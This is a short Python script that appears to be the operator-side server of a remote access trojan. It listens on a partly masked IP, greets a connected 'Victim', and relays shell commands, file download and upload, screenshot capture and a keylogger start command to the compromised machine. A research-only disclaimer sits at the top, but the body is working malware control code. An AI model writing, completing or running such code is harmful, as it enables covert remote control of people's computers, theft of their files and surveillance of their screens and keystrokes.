#!/usr/bin/python
# ⚠️ WARNING: This code is for cybersecurity RESEARCH and EDUCATIONAL purposes only.
# Do NOT use in unauthorized environments. Misuse may violate laws.

import socket
import json
import base64
import datetime

HostIP = "210.240.*.*"  # 已遮蔽
HostPort = 54321


def reliable_send(data):
    json_data = json.dumps(data)
    target.send(bytes(json_data, encoding="utf-8"))


def reliable_recv():
    json_data = bytearray(0)
    while True:
        try:
            json_data += target.recv(1024)
            return json.loads(json_data)
        except ValueError:
            continue


s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
s.bind((HostIP, HostPort))
s.listen()

print("Server started, waiting for connection...")
target, ip = s.accept()
print("Victim connected:", ip)

while True:
    command = input("* Shell#~%s: " % str(ip))
    reliable_send(command)

    if command == "q":
        break
    elif command[:2] == "cd" and len(command) > 1:
        continue
    elif command[:8] == "download":
        result = reliable_recv()
        if result[:4] != "[!!]":
            with open(command[9:], "wb") as file_down:
                file_down.write(base64.b64decode(result))
        else:
            print(result)
    elif command[:6] == "upload":
        try:
            with open(command[7:], "rb") as file_up:
                content = file_up.read()
                reliable_send(base64.b64encode(content).decode("ascii"))
        except:
            failed = "[!!] Fail to upload!"
            reliable_send(failed)
            print(failed)
    elif command[:10] == "screenshot":
        image = reliable_recv()
        if image[:4] != "[!!]":
            ss_file = "screen_" + str(ip) + datetime.datetime.now().strftime("_%Y-%m-%d_%H%M%S") + ".jpg"
            with open(ss_file, "wb") as screen:
                screen.write(base64.b64decode(image))
        else:
            print(image)
    elif command[:12] == "keylog_start":
        continue
    else:
        result = reliable_recv()
        print(result)

s.close()
